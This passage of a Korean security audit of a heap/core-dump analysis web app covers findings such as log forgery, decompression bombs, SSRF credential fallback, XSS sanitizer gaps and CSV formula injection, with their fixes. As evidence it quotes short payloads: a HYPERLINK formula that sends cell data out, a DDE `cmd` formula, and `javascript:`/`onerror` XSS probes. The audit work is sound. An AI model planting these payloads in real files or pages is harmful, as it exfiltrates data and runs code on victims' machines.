- 근거: 코드 확인 + **재현**(실제 클래스). `a.staging/usr/lib64/libvictim.so` 가 있는 상태에서 코어 `a` 에 번들을 올리자 `a.staging/` 가 통째로 지워졌다. 없는 코어 이름으로도 번들 디렉토리가 만들어졌다.
- 조치 방향(안): 실행 파일·코어는 덮어쓰지 않는 이동(또는 같은 이름 409)으로 바꾼다. 번들 업로드는 코어 존재를 확인한다. staging 은 `tmp/` 아래 UUID 경로로 옮긴다.
- 상태: **조치됨(2026-12-18)** — 코어 같은 이름 409, 실행 파일은 '이 코어에만 연결된 것만 교체 · 같은 내용이면 재사용 · 그 밖 409', 남의 코어를 실행 파일로 연결 거부(첨부·Files 페어링 포함), 번들은 코어가 있을 때만, staging 은 `tmp/sysroot-staging-*`. 8절

### S3-010 [하·**조치됨** 2026-12-18] 업로드 파일명 제어문자로 감사 로그를 위조한다
- 기준: 행안부 1-3 · 4절(로그) · CWE-117
- 내용: multipart 파일명은 따옴표 안 LF 나 `filename*=UTF-8''…%0D%0A…` 로 줄바꿈을 실을 수 있다. 실제 Tomcat 11.0.30 multipart 파서를 메모리에서 돌려 LF·CRLF·ESC·TAB·선행 `-` 가 앱까지 전달되는 것을 확인했다. 그런데 앱의 이름 정리는 다음 정도뿐이다.
  - 힙: `getName()` 만 한다(`FileManagementService.java:297`).
  - 코어: NUL·`..`·`/`·`\` 만 거부한다.
  - GC·스레드: 같은 수준 + 480자 상한.
  - sysroot `safeUploadName`(`CoreDumpSysrootService.java:408~416`): 주석은 '제어문자 제거'라 하지만 NUL 만 지운다.

  원문 이름을 그대로 로그에 남기는 곳이 여럿이다(`HeapFileApiController:108·126`, `HeapDumpViewController:753`, `FileManagementService:303`, `CoreDumpApiController:84·88·101·385`, `GcLogApiController:113`, `ThreadDumpApiController:143`). 로그 패턴 `%msg%n` 은 줄바꿈을 그대로 낸다. 그래서 `[…] action=delete … by=admin` 같은 가짜 감사 줄을 넣을 수 있다. 이름은 DB 에도 그대로 들어가 이후 로그마다 다시 찍힌다.
- 하류는 안전하다: MAT·gdb 는 인자 배열 + 절대경로라 선행 `-` 가 옵션이 되지 않는다. 응답 헤더는 `HttpHeaderValues` 가 ASCII 로 바꾼다. 셸 문자열에는 업로드 이름이 들어가지 않는다.
- 조치 방향(안): 업로드 이름에서 `\p{Cntrl}`·U+0085·U+2028·U+2029 를 거부한다(공용 검증 하나로). 로그 위조 전반(로그 패턴 `%replace` 등)은 S6 에서 함께 정한다.
- 상태: **조치됨(2026-12-18, 업로드 이름)** — 공용 `FilenameValidator.hasControlChars` 로 거부(힙·코어·GC·스레드), sysroot 번들 안 이름은 지움, 검증 전 원문 이름 로그는 `logSafe`. 로그 패턴 `%replace` 같은 로그 위조 전반은 S6 에 남는다. 7절

### S3-011 [하] 힙 덤프 `.gz` 해제에 출력 상한이 없다
- 위치: `service/FileManagementService.java:641~665`.
  - 여유 공간 검사가 'gz 크기 × 3' 뿐이다(`:645`). 해제 루프는 출력 바이트를 세지 않는다.
  - 입구: `y.hprof.gz` 업로드 → `GET /analyze/progress/y.hprof` → `HeapDumpAnalyzerService.java:3006~3008`.
  - `decompressGzTo`(`:3945~3952`)도 같은 패턴이다. 다만 분석에 성공한 덤프에서만 닿는다.
- 근거: **재현**. 130,478바이트 gz 가 134,217,728바이트 파일이 됐다(1029:1, 0.4초). 해제본은 원본으로 남는다.
- 영향: 20MB 업로드가 약 20GB 파일이 된다. `/opt`(현재 여유 2.4GB)가 차면 같은 파일시스템을 쓰는 분석·업로드가 실패한다. 업로드 상한이 원래 20GB(`spring.servlet.multipart.max-file-size`)라 디스크를 채우는 것 자체는 새 능력이 아니고 대역폭 증폭이다. 그래서 '하' 로 둔다(교차 검토는 '중' — 6절).
- 조치 방향(안): 해제 루프에 바이트 상한(예: 업로드 상한)과 주기적인 여유 공간 검사를 넣는다. S7 과 함께 한다.
- 상태: 미조치 → S7 과 함께

### S3-012 [하] RAG 연결 시험이 저장된 자격 증명을 요청한 URL 로 보낸다 (ADMIN)
- 기준: 행안부 1-12 · CWE-918 · 2-5(중요정보 전송)
- 위치: `controller/HeapAiApiController.java:1095~1160`.
  - `POST /api/settings/rag/test`(ES), `/rag/chroma/test`, `/rag/embedding/test` 는 저장하지 않은 폼 값(`url`·`chromaUrl`·`apiUrl`)으로 접속한다.
  - 그런데 비밀번호·API 키·토큰을 비워 보내면 **저장된 값을 쓴다**(`RagService.pickStr` `:636`, 토큰은 컨트롤러가 빈 값을 지워 폴백하게 한다).
- 내용: ADMIN 세션이면 URL 만 자기 서버로 바꿔 시험을 눌러 저장된 ES 비밀번호·임베딩 API 키·Chroma 토큰을 받아 낼 수 있다. 화면은 이 값들을 가려 보여 준다(`SecretValue`). 이것이 그 가림을 우회하는 길이다. 응답의 일부(Chroma `version` 등)는 화면에 돌아오므로 내부망 GET 응답을 조금 읽는 SSRF 도 된다.
  - DB 연결 시험(`HeapSystemApiController.java:372`)은 비밀번호를 폴백하지 않는다 — 양호.
  - LLM 연결 시험은 저장값만 쓴다 — 양호.
- 전제 조건·영향: ADMIN 권한(또는 S3-001 로 얻은 관리자 세션)이 필요하다. USER 가 HTTP 목적지를 정하는 경로는 없다(4절). SSH 목적지는 S3-015.
- 조치 방향(안): URL 이 저장값과 다르면 저장된 자격 증명을 쓰지 않는다. 폼에 새로 입력한 자격 증명만 쓴다.
- 상태: 미조치 → S5 와 함께

### S3-013 [하·**조치됨** 2026-12-18] MAT HTML 심층 방어 — 정제기가 `javascript:` 링크를 허용하고, MAT 원문을 같은 출처로 낸다 (S1-012 확정)
- 위치
  - `util/HtmlSanitizer.java:45` `allowUrlProtocols("http", "https", "javascript")`. 이 정제를 거친 MAT HTML 은 다음 세 곳으로 나간다.
    - `th:utext`(`templates/analyze.html:1506·1514`)
    - 컴포넌트 상세(`static/js/analyze.js` 상세 보기)
  - `controller/HeapReportApiController.java:296` `GET /report/{f}/mat-page/**`.
    - MAT ZIP 안의 HTML 을 정제 없이 `text/html` 로 낸다(`suppressMatProtocolLinks` 만, `:340`).
    - 이 응답을 쓰는 곳은 다음 둘이다.
      - iframe 4개(`analyze.html:1456~1496`, `sandbox` 없음)
      - 스택 트레이스 모달의 폴백(`analyze.js:340`, 프레임 파싱이 0건이면 원문을 `innerHTML` 로 넣음)
- 근거: **실측**
  - 정제기에 `<a href="javascript:alert(1)">` 를 넣으면 `javascript:alert%281%29` 로 남는다. 브라우저는 이 URL 도 실행한다.
  - 조작 덤프(클래스명·스레드명·시스템 속성에 `<img onerror>`)를 실제 MAT 1.16 로 돌렸다.
    - 산출물 HTML 전체에서 원문 `<img` 가 0건이었다. 본문은 `&lt;`, 속성은 `&#39;` 로 이스케이프돼 있었다.
    - MAT 링크는 `mat://object/0x…`·`pages/N.html` 같은 주소뿐이고, 스크립트는 MAT 자체 `code.js` 뿐이었다.
- 판정: **지금은 공격 경로가 없다.** 방어가 'MAT 가 이스케이프한다' 한 겹뿐이다. MAT 결함이나 판본 변경이 그대로 저장형 XSS 가 된다.
- 조치 방향(안)
  - 정제기에서 `javascript` 프로토콜을 빼고, 깨진 링크는 `href` 를 지우는 방식으로 바꾼다.
  - `mat-page` 응답에 `Content-Security-Policy: sandbox allow-scripts`(또는 iframe `sandbox`)를 붙여 다른 출처로 격리한다.
  - `analyze.js:340` 폴백은 정제기를 거치거나 `textContent` 로 넣는다.
- 상태: **조치됨(2026-12-18)** — 정제기 `javascript` 제거 + http(s) 아닌 href 삭제, `mat-page` 응답에 해시 기반 CSP(iframe `sandbox` 는 클래스명 링크·세션 쿠키가 깨져 쓰지 않음), 폴백은 글자만. 8절

### S3-014 [하·**조치됨** 2026-12-18] 전송 이력 CSV 가 수식을 중화하지 않는다 — USER 가 정한 서버 이름이 엑셀 수식이 된다
- 기준: 행안부 1-4(출력 인코딩) · CWE-1236 · OWASP 'CSV Injection'
- 위치: `controller/ServerController.java:677` `renderCsv` → `:701` → `util/CsvCodec.java` `cell`(따옴표 처리만). 입구는 `GET /api/servers/transfers/export`(`:504`, `/api/servers/**` 규칙이라 USER 도 내려받는다).
- 내용: 셀 값 중 서버 이름(`ServerController.java:118·189`, 검사 없음)은 USER 가 정한다. 원격 파일명·원격 경로·오류 문구(ssh stderr)는 원격 서버가 정한다. `=`·`+`·`-`·`@` 로 시작하는 값이 그대로 셀이 되므로 엑셀에서 `=HYPERLINK("http://…/?d="&A2,"상세")` 같은 수식이 된다. 같은 앱의 LLM Guard 이력 내보내기는 이미 중화한다(`LlmGuardAdminController.java:367` `safeCell`). RAG 학습 데이터 내보내기(`RagCorpusService.java:548`, ADMIN)도 `CsvCodec.write` 를 써서 같다.
- 근거: 코드 확인 + 교차 검토가 실제 `CsvCodec.cell` 로 `=HYPERLINK(…)`·`=cmd|' /C calc'!A0` 가 그대로 나오는 것을 확인했다.
- 전제 조건·영향: USER 면 된다. 피해자가 CSV 를 엑셀로 열고 경고를 승인해야 한다(최신 엑셀은 외부 내용·DDE 를 기본으로 막는다). 다른 행의 값을 외부로 보내는 링크가 주된 위험이다.
- 조치 방향(안): `CsvCodec.cell` 에 `safeCell` 규칙을 옮겨 한 곳에서 중화한다(내보내기 전용 함수로 분리 — RAG 가져오기 파싱과 왕복이 깨지지 않게).
- 상태: **조치됨(2026-12-18)** — `CsvCodec.spreadsheetCell`/`neutralizeFormula` 한 곳으로 모아 전송 이력·LLM Guard 내보내기가 함께 쓴다. RAG 학습 CSV 는 기계용이라 중화하지 않는다. 7절

### S3-015 [하·**수용** 2026-12-19] USER 가 등록한 host:port 로 SSH 연결 시험을 해 내부 포트 상태를 알아낸다
- 기준: 행안부 1-12(SSRF) · CWE-918
- 위치: `POST /api/servers`·`PUT /api/servers/{id}`(USER) → `POST /api/servers/{id}/test`(`ServerController.java:239`) → `service/RemoteDumpService.java:244` `testConnection`. host·port 는 형식만 검사한다(`validateSshTarget`). 실패하면 ssh stderr 를 정리한 문구를 응답 `message` 로 돌려준다(`sshFailureReason` `:1676`).
- 내용: 앱 서버를 거쳐 내부망 아무 주소·포트로 ssh 접속을 시도하고, `Connection refused`·`timed out`·SSH 가 아닌 응답(`kex_exchange_identification`) 같은 차이로 포트 상태를 알아낸다. HTTP 본문을 읽지는 못한다. 접속에는 앱의 SSH 키가 쓰이지만 공개키 인증은 개인키를 보내지 않는다.
- 근거: 코드 추적(정적). 실제 내부 주소로 접속 시험은 하지 않았다(S0 결정 6). S4 교차 검토가 처음 짚었고 S4 는 S1-006 결정 자료로만 남겼다. 행안부 1-12 판정을 위해 여기서 번호를 붙인다.
- 전제 조건·영향: USER 면 된다. 앱 서버의 망 위치에서 하는 포트 탐지다. USER 가 원격 서버를 등록·수정할 수 있는 것은 S1-006(공유 자원 정책, 사용자 답 대기)에 달렸다.
- 조치 방향(안): S1-006 답에 따라 서버 등록·수정을 ADMIN 으로 옮기거나, 연결 시험 응답을 '성공/실패' 고정 문구로 줄이고 상세는 로그에만 남긴다.
- 상태: **수용(2026-12-19, 사용자 결정)** — "S3-015은 내부망에 해당하기에 건너뜁니다." 앱 서버가 닿는 곳이 내부망뿐이라 조치하지 않는다. **다음 단계에서 다시 발견으로 올리지 말 것.** 서버 등록·수정 권한은 S1-006 답과 별개로 남는다

### S3-016 [정보] 누수 규칙 권장 조치는 HTML 로 렌더되고 템플릿 치환값을 이스케이프하지 않는다
- 위치
  - `templates/analyze.html:1085` `th:utext="${s.advice}"`
  - `util/LeakRuleTemplate.java` `formatValue`(무이스케이프)
  - `util/LeakSuspectAdvisor.java:36~50` 치환값 추출 정규식
- 내용: 권장 조치 템플릿은 ADMIN 이 쓰는 HTML 이다(`<ol><li>`). 이것은 설계다.
  - 이 템플릿의 `{className}`·`{classLoader}` 같은 치환값은 덤프에서 온다.
  - 클래스명 정규식은 `[\w.$\[\]<>]+`, 클래스로더는 `(.*?)` 로 아무 문자다.
  - 앱 파서가 MAT 의 이스케이프를 되돌린 텍스트에서 뽑는다. 조작 덤프로 `dominatorTreeEntries[].className` 에 원문 `<img …>` 가 남는 것을 확인했다.
- 판정: 저장소의 기본 규칙 164개 중 권장 조치에 덤프 변수를 쓰는 것은 **0개**다. 설명(explanation)은 변수를 쓰지만 `th:text` 로 나간다. 그래서 지금은 경로가 없다. 관리자가 권장 조치에 덤프 변수를 넣는 순간 덤프 유래 XSS 가 된다.
- 조치 방향(안): `LeakRuleTemplate` 이 치환값을 HTML 이스케이프한다(템플릿 리터럴은 그대로).
- 상태: 정보

### S3-017 [정보] 업로드 실패 잔존물 · 오류 응답의 서버 절대경로
- 실패 잔존물
  - 힙 업로드는 `Files.copy` 가 실패해도 부분 파일을 남긴다(`FileManagementService.java:327~331`). 재현에서 1,500바이트 파일이 남았고, 같은 이름 재업로드가 '동일한 이름' 으로 거부됐다.
  - GC·코어 업로드도 실패 시 정리하지 않는다. GC 는 `exists` 검사와 `transferTo` 사이 경합에서 덮어쓴다(`GcLogApiController:99·104`).
- 긴 이름: 힙·코어는 이름 길이 제한이 없다. GC·스레드 상한 480자는 리눅스 `NAME_MAX`(255바이트)보다 크다. 넘으면 응답의 `e.getMessage()` 에 `/opt/heapdumps/dumpfiles/…: File name too long` 같은 서버 절대경로가 실린다(`HeapFileApiController:136`, 코어 `:115`, GC `:125`, 스레드 `:154`).
- `.gz` 짝: `X.hprof` 가 있을 때 `X.hprof.gz` 업로드가 허용된다. 이 파일은 다음 기동 정리나 분석 시작 때 조용히 지워진다(`FileManagementService:317~318` 은 반대 방향만 검사).
- 조치 방향(안): 실패 시 `finally` 로 정리한다. 이름 길이를 255바이트로 제한한다. 오류 응답에서 예외 메시지 대신 고정 문구를 쓴다(S6 '오류 메시지 노출' 과 함께).
- 상태: 오류 응답의 절대경로는 **조치(2027-01-01, S6-006)** · 업로드 실패 잔존물은 S7 에서 본다
### S3-018 [정보] 검색어의 LIKE 와일드카드를 이스케이프하지 않는다
- 위치: 다음 세 곳은 `"%" + q + "%"` 를 바인딩한다.
  - `controller/ServerController.java:576`(전송 이력)
  - `service/AccountRequestService.java:117`(계정 신청, ADMIN)
  - `service/llmguard/LlmGuardLogService.java:113`(ADMIN)
- 내용: 값은 바인딩돼 SQL 삽입은 없다. `%`·`_` 가 와일드카드로 해석될 뿐이다(검색 결과가 넓어진다). AI 채팅 검색은 이미 이스케이프한다(`AiChatController` `|` ESCAPE). 점검 도구가 지적하면 소명할 수 있는 수준이다.
- 상태: 정보

### S3-019 [정보] MAT 로그 조회 범위 계산 오버플로 (500 응답)
- 기준: 행안부 1-14
- 위치: `controller/HeapReportApiController.java:153~158` `getMatLog` — `start + limit` 이 `int` 로 넘쳐 음수가 되고, 음수 `offset` 도 막지 않는다.
- 근거: 교차 검토가 `limit=2147483647` 로 `StringIndexOutOfBoundsException` 을 확인했다. 코드로 다시 확인했다.
- 영향: 오류 응답(500)뿐이다. 다른 원문 보기(`count`)는 이미 `Math.min` 으로 묶는다.
- 조치 방향(안): `offset`·`limit` 을 0 이상·상한 이하로 묶는다.
- 상태: 정보

## 4. 양호·해당 없음 (근거 포함)

### 4.1 항목별

| 항목 | 판정 | 근거 |
|---|---|---|
| SQL 삽입(1-1) | 양호 | `JdbcTemplate` 는 모두 `?` 바인딩이다(`AdminController.java:477`, `UserSessionService`). `@Query` 25개는 모두 상수다. `Specification` 은 `cb.like`·`cb.equal` 바인딩이다. 정렬은 허용 목록이다(`ServerController.java:559` `isAllowedSortField`). 컨트롤러가 `Pageable` 을 요청에서 바인딩하지 않는다. 계획서의 'SQL 상수 연결 2곳' 은 상수 문자열이었다 |
| 코드 삽입(1-2) | 해당 없음 | `ScriptEngine`·SpEL `ExpressionParser`·OGNL·Groovy 사용 없음. `Class.forName` 은 상수(`org.mariadb.jdbc.Driver`) 하나. Thymeleaf 전처리 `__${…}__` 없음, 비이스케이프 인라인 `[(…)]` 없음 |
| 인라인 JS(H22) | 양호 | 3.1.7 이 `<`·`/`·따옴표·U+2028/2029 를 JS 이스케이프한다. 실제 `SpringTemplateEngine` 으로 `[[…]]` 에 문자열·리스트·맵 페이로드를 넣어 확인했다. 속성(`th:data-*`·`th:title`·`th:attr`)은 HTML 이스케이프한다 |
| MAT 산출물의 덤프 문자열 | 양호(실측) | 조작 덤프로 MAT 를 돌린 결과 원문 태그 0건(S3-013). 앱 파서·서버 렌더(`th:text`·`th:data-*`)도 이스케이프한다 |
| 경로 조작(1-3) — 파일명 입력 | 양호 | 힙 경로 변수는 `FilenameValidator.validate`, GC·스레드는 `validateSafe`+480자, 코어는 `validateCoreDumpFilename` 을 거친다. 리비전 `rev` 와 `address` 는 정규식으로 검사한다. 스레드 덤프 원문 `?file=` 은 그 분석의 구성 파일 목록 안에서만 고른다(`ThreadDumpAnalyzerService.java:792~797`). 원격 전송 로컬 이름은 `validateRemotePath`·`getName()`·덮어쓰지 않는 이동을 쓴다. 분류 이동도 덮어쓰지 않는다 |
| MAT 페이지 경로 | 양호 | `getRequestURI` 를 한 번만 디코드하고 `..`·`/`·`\` 를 거부한다(`HeapReportApiController.java:319·323`). 그 값은 ZIP 엔트리 조회 키라 파일 경로가 아니다. `StrictHttpFirewall` 이 `%2e`·`%2f`·`%25` 를 거부해 이중 디코드도 없다 |
| `getName()` 경계 | 양호 | 경로 변수의 `..` 는 Tomcat 정규화와 방화벽이 막는다. 본문 값은 S3-005 에서 다뤘다(닿는 파일이 하나의 고정 이름뿐) |
| 심볼릭 링크 | 해당 없음 | 사용자가 링크를 만들 경로가 없다. 압축 해제는 링크를 만들지 않는다. 앱이 MAT 작업 디렉토리에 만드는 링크는 대상이 일반 파일이다 |
| 압축 해제 — sysroot 번들 | 양호(실측 11가지) | `..`·절대경로·긴 PAX 이름·zip `../` 를 거부한다. 심볼릭·하드링크·FIFO 는 만들지 않는다. setuid `04755` 는 `rw-r--r--` 로 풀린다. 1GB(실제 복사량)·2,000개 상한이 있다(`CoreDumpSysrootService` `extractBundleSafely`) |
| 압축 해제 — RAG ZIP | 양호 | ADMIN. 메모리에서만 처리한다. 20MB·200개 상한, basename, 링크는 건너뛴다(`RagZipCodec.java:44~83`) |
| 압축 해제 — 스레드 덤프 `.gz` | 양호 | 해제 바이트와 줄 길이를 읽는 도중에 제한한다(`ThreadDumpEngine.java:378~423`). GC 는 S3-002, 힙은 S3-011 |
| MAT 결과 ZIP | 정보 | `getSize()>10MB` 는 위조 ZIP 이면 우회된다. 하지만 ZIP 을 만드는 것이 MAT 이고 사용자가 `data/` 에 파일을 둘 길이 없다 |
| 업로드 저장 위치 | 양호 | 업로드 디렉토리를 서빙하는 핸들러가 없다(`addResourceHandlers` 는 classpath 글꼴뿐, `static-locations` 설정 없음). 내려받기는 `attachment` + `octet-stream` 이다. 그래서 웹셸·업로드 파일 XSS·이중 확장자 공격은 해당 없다 |
| 업로드 파일 실행 | 해당 없음 | 실행 권한을 주지 않는다. gdb 는 심볼만 읽는다(`--nx`, `run` 없음). MAT·gdb 는 인자 배열 + 절대경로를 쓴다 |
| 확장자 제한 해제 토글 | 양호 | ADMIN 전용(`HeapSystemApiController.java:141` + `SecurityConfig`), 감사 로그. 켜도 경로 검사는 그대로다 |
| 오픈 리다이렉트(1-7) | 양호 | `redirect:` 는 모두 고정 접두 + `HttpHeaderValues.pathSegment` 다. `sendRedirect` 는 고정 경로나 서버가 정한 코드다. 로그인 성공 이동은 `/` 고정이다. `returnUrl`·`next` 같은 파라미터가 없다. 클라이언트 이동(`location.href`)도 모두 고정 접두 + `encodeURIComponent` 다. `?file=` 프리셀렉트는 `textContent`·검색창에만 쓴다 |
| HTTP 응답 분할(1-13) | 양호 | `Content-Disposition` 은 모두 `HttpHeaderValues` 를 거친다. 비ASCII·`"`·`\` 를 `_` 로 바꾸고 RFC 5987 로 싣는다. 나머지 헤더 값은 숫자·상수다. Tomcat 11 도 CR/LF 를 거부한다 |
| XML·XXE(1-8·1-9) | 해당 없음 | 앱 코드에 XML 파서가 없다. openhtmltopdf 는 템플릿이 만든 XHTML 만 파싱한다. 인쇄 템플릿에 `th:utext` 가 없어 사용자 값이 마크업이 될 수 없다. `baseUri` 는 `null` 이다(`PdfReportService.java:95`) |
| LDAP(1-10) | 해당 없음 | `javax.naming`·LDAP 사용 없음 |
| SSRF(1-12) — USER | 양호(HTTP) | 외부 HTTP 목적지(LLM·ES·임베딩·Chroma)는 모두 ADMIN 설정이다. 연결 시험 5종도 ADMIN 이다(`/api/settings/**` POST, `/api/llm/test-connection`). ADMIN 의 자격 증명 폴백은 S3-012, USER 의 SSH 목적지는 S3-015 |
| 정수(1-14) | 양호(1곳 정보) | 원문 보기 `count` 는 `Math.min(RAW_PAGE_MAX, …)` 로 묶는다. 페이지 크기는 1~100 으로 묶는다. 파서 숫자 변환은 `parse*Safe` 다. MAT 로그 조회만 범위 오버플로가 있다(S3-019) |
| 보안 결정 입력(1-15) | 양호 | 역할·소유자를 요청 값으로 정하지 않는다(AI 채팅 `user` 파라미터는 ADMIN 만 쓴다, `AiChatController.java:96`). IP 는 `ClientIp.resolve`(S1-011 조치)를 쓴다. `AdminController.forwardedSummary` 는 표시용이고 IP 문자만 남긴다 |
| 형식 문자열(1-17) | 양호 | 비상수 `String.format` 이 없다. 비상수 로거 포맷 2곳은 내부 상수 문자열이다 |
| 정규식 | 양호(사용자) | USER 입력으로 정규식을 만드는 곳이 없다. ADMIN 정규식 중 LLM Guard 는 시간 상한(`DeadlineCharSequence`)이 있다. 누수 규칙(`LeakSuspectAdvisor.java:98`)은 시간 상한이 없다 → S7. `JvmHeapCapture.java:602` 는 `Pattern.quote` 를 쓴다 |
| DNS 의존 결정(7-1) | 해당 없음 | `getRemoteHost`·`InetAddress.getByName`·`Host` 헤더 판정 없음 |
| 401곳 DOM 싱크 | 양호 391곳 | 안전-상수 186 · 안전-이스케이프 182 · 안전-출처 23(숫자·서버 고정값 — Java 모델 타입으로 확인) · 발견 9(S3-001·006·007) · MAT 전제 1(S3-013). `Common.escHtml` 은 `& < > " '` 를 바꾼다. `renderChatMarkdown`·`mdRender` 는 먼저 이스케이프하고 속성을 만들지 않아 LLM 출력에도 안전하다 |

### 4.2 업로드 엔드포인트

| 엔드포인트 | 권한 | 확장자 | 내용 검사 | 같은 이름 | 실패 정리 | 발견 |
|---|---|---|---|---|---|---|
| `/upload`, `/api/upload`(힙) | USER | 허용 목록(ADMIN 토글로 해제) | 없음 | 거부 | 부분 파일 남음 | S3-008·010·011·017 |
| `/api/core-dump/upload` | USER | 없음(의도) | 없음(의도) | 덮어씀 | 없음 | S3-009·010 |
| `/api/core-dump/{f}/exec` | USER | 없음 | 없음 | 덮어씀, 로그 없음 | 없음 | S3-009 |
| `/api/core-dump/{f}/libs` | USER | 매직 바이트 | 매직 바이트 | 병합(의도) | `finally` | S3-009 |
| `/api/gc-log/upload` | USER | 없음 | 형식 판별 | 거부(경합 시 덮어씀) | `UNKNOWN` 만 | S3-002·010·017 |
| `/api/thread-dump/upload` | USER | 없음 | 형식 판별(상한 있음) | 거부 | `finally` | — |
| `/api/settings/rag/*/import` | ADMIN | 없음 | ZIP 매직·텍스트 | DB 정책 | `finally` | — |

### 4.3 `th:utext` 5곳

| 위치 | 값 | 판정 |
|---|---|---|
| `analyze.html:1085` | 누수 권장 조치 | ADMIN HTML(설계) — S3-016 |
| `analyze.html:1506·1514` | MAT 히스토그램·스레드 개요 | 정제기 통과 — S3-013 |
| `gc-log/analyze.html:393` | GC 결과 JSON | S3-003 |
| `index.html:948` | 대시보드 탐지 JSON | S3-003 |

### 4.4 행안부 항목별 판정 (부록 A)

| 항목 | 판정 | 근거 |
|---|---|---|
| 1-1 SQL 삽입 | 양호 | 4.1 'SQL 삽입'. LIKE 와일드카드만 정보(S3-018) |
| 1-2 코드 삽입 | 해당 없음 | 4.1 '코드 삽입' |
| 1-3 경로 조작 및 자원 삽입 | **발견** | S3-004(소스 보기 우회) · S3-005(인사이트 키) · S3-008(삭제 접두 일치). 경로 탈출·zip slip 은 없다(4.1) |
| 1-4 크로스사이트 스크립트 | **발견** | S3-001(중) · S3-003 · S3-006 · S3-007 · S3-013 · S3-014(CSV 출력) · S3-016(정보). 인라인 JS 는 양호(H22) |
| 1-6 위험한 형식 파일 업로드 | **발견** | S3-002(중) · S3-009 · S3-010 · S3-011 · S3-017(정보). 웹셸·업로드 파일 서빙은 해당 없음(4.2) |
| 1-7 신뢰되지 않는 URL 자동접속 | 양호 | 4.1 '오픈 리다이렉트' |
| 1-8 XML 외부 개체 참조 | 해당 없음 | 4.1 'XML·XXE' |
| 1-9 XML 삽입 | 해당 없음 | 같은 근거 |
| 1-10 LDAP 삽입 | 해당 없음 | 4.1 'LDAP' |
| 1-12 서버사이드 요청 위조 | **발견** | S3-012(ADMIN, 자격 증명 폴백) · S3-015(USER, SSH 포트 탐지). USER 가 HTTP 목적지를 정하는 경로는 없다 |
| 1-13 HTTP 응답분할 | 양호 | 4.1 'HTTP 응답 분할' |
| 1-14 정수형 오버플로우 | 정보 | S3-019 — 오류 응답뿐 |
| 1-15 보안기능 결정에 사용되는 부적절한 입력값 | 양호 | 4.1 '보안 결정 입력' |
| 1-17 포맷 스트링 삽입 | 양호 | 4.1 '형식 문자열' |
| 7-1 DNS lookup 에 의존한 보안결정 | 해당 없음 | 4.1 'DNS 의존 결정' |

## 5. 다음 단계로 넘기는 것 · 남은 확인

| 받는 단계 | 항목 |
|---|---|
| **사용자 결정** | **12-15 S3-001 조치 · 16:31 운영 반영(2.7.15 유지)**. S3-002(중) 조기 조치 여부. 나머지 '하'는 S11 에서 묶어도 된다 |
| S5 | S3-012 연결 시험 자격 증명 폴백, ES `ssl-verify=false`(H5)에서 S3-007 의 LLM 응답 경로 |
| S6 | S3-010 로그 위조(로그 패턴 `%replace`, `AuthUtil.logSafe` 일괄 적용), S3-017 오류 응답의 예외 메시지·절대경로 |
| S7 | S3-002·S3-011 압축·줄 길이 상한(회귀 테스트), 누수 규칙 정규식 시간 상한, MAT 결과 ZIP `getSize` |
| S8 | 힙·비교 AI 분석이 클라이언트 프롬프트를 받는 구조(S3-001·005 와 겹침), LLM 출력 렌더링의 프롬프트 주입 시나리오 |
| S9 | 사내망 2.7.10 의 Thymeleaf 3.1.5(H22 재현) — 반입 시 해소 |
| S10 | S3-001·S3-003 을 검증용 계정으로 운영 화면에서 재현할지(검증용 계정 승인 보류 중) |
| S6(H13) | CSP 가 없다(12-11 실측). S3-001·S3-006 같은 XSS 의 완화책이 없다는 뜻이라, CSP 설계 때 인라인 `onclick`·`<script>` 의존도를 함께 본다 |
| S1-006 답 | S3-015(서버 등록·연결 시험 권한), S3-005 의 'USER 가 남의 덤프를 AI 분석' 범위 |

## 6. AI 교차 검토

결론을 알려 주지 않은 독립 에이전트에게 같은 범위(계획 S3 항목 1~10과 행안부 1-x 목록)만 주고 공격자 관점으로 다시 보게 했다. 조건은 저장소 읽기 전용, 앱·원격·DB 접속 금지, 스크래치 실험만 허용이다. 에이전트는 XSS 화면 검토를 하위 검토 2건으로 다시 나눴다. 나온 항목은 직접 검증한 것만 반영했다.

| 교차 검토 항목 | 판정 | 반영 |
|---|---|---|
| [상] `coreexec` 로 원격 경로 검사를 건너뛰어 원격 파일 반출 · USER 가 `PUT /api/servers/{id}` 로 탐지 경로를 `/` 로 바꿈 | 맞다(코드). **이미 S4-001(사용자 수용, 제작자 의도)·S4 '두 번째 길'(S1-006)** 이다 — S4 결정에 따라 다시 올리지 않는다 | 반영 안 함 |
| [상] 비교 화면 AI 결과 저장형 XSS | 같은 결론. 에이전트는 '상'으로 봤다. 피해자가 그 화면을 열어야 해서(사용자 상호작용) 마스터 2절 기준 '중' 을 유지한다. 에이전트는 node 시뮬레이션, 이쪽은 헤드리스 Chrome 실행 | S3-001 |
| [중] GC 로그 gzip 한 줄로 OOM | 같은 결론. 에이전트가 운영과 같은 최대 힙 512MB 에서 583KB 로 재현했다 | S3-002 근거 보강 |
| [중] 힙 `.gz` 해제 상한 없음 → 디스크 고갈 | 같은 결론(둘 다 재현). 업로드 상한이 원래 20GB 라 증폭일 뿐이어서 '하' 유지 | S3-011 |
| [중] AI 인사이트를 아무 키로 위조 저장 | 같은 결론. 무결성 문제라 '하' 유지(USER 는 원래 남의 덤프를 AI 분석할 수 있다 — S1-006) | S3-005 |
| [하] 코어 소스 보기 잔여 노출 | 같은 결론. 에이전트는 추정, 이쪽은 `#line` 으로 재현 | S3-004 |
| [하] SSH 연결 시험으로 내부 포트 탐지 | 맞다(코드). S4 교차 검토도 짚었던 것 | **S3-015 신규** |
| [하] 전송 이력 CSV 수식 미중화 | **맞다(코드)** — 새로 찾은 것. LLM Guard 내보내기만 중화하고 있었다 | **S3-014 신규** |
| [하] 코어·실행 파일 같은 이름 덮어쓰기 | 같은 결론(이쪽은 번들 이름 선점·staging 충돌까지 재현) | S3-009 |
| [하] 히스토리 삭제 접두 일치 | 같은 결론(둘 다 재현) | S3-008 |
| [정보] `getMatLog` 범위 오버플로 | **맞다(코드)** — 새로 찾은 것 | **S3-019 신규** |
| [정보] 파일명 제어문자 → 로그 위조 | 같은 결론. 에이전트는 추정, 이쪽은 Tomcat 파서로 재현 | S3-010 |
| [하] 업로드 실패 문구 `innerHTML` — 공격자가 HTML 이름을 선점하면 같은 이름을 올리는 사람의 화면에서 실행 | 싱크는 맞다. 피해자가 그 이름의 파일을 직접 골라야 해서 셀프 수준으로 본다 | S3-007 비고 |
| [하] `escHtml` 뒤 `replace(/'/…)` 무효 패턴 | 같은 결론. `analyze.js:2202·2705`(지금은 고정 값)를 덧붙였다 | S3-006 |
| [하] LLM 연결 시험 결과 `innerHTML` | 같은 결론 | S3-007 |
| [하] JSON 데이터 섬 `<!--<script>` | 같은 결론(둘 다 Chrome 재현) | S3-003 |
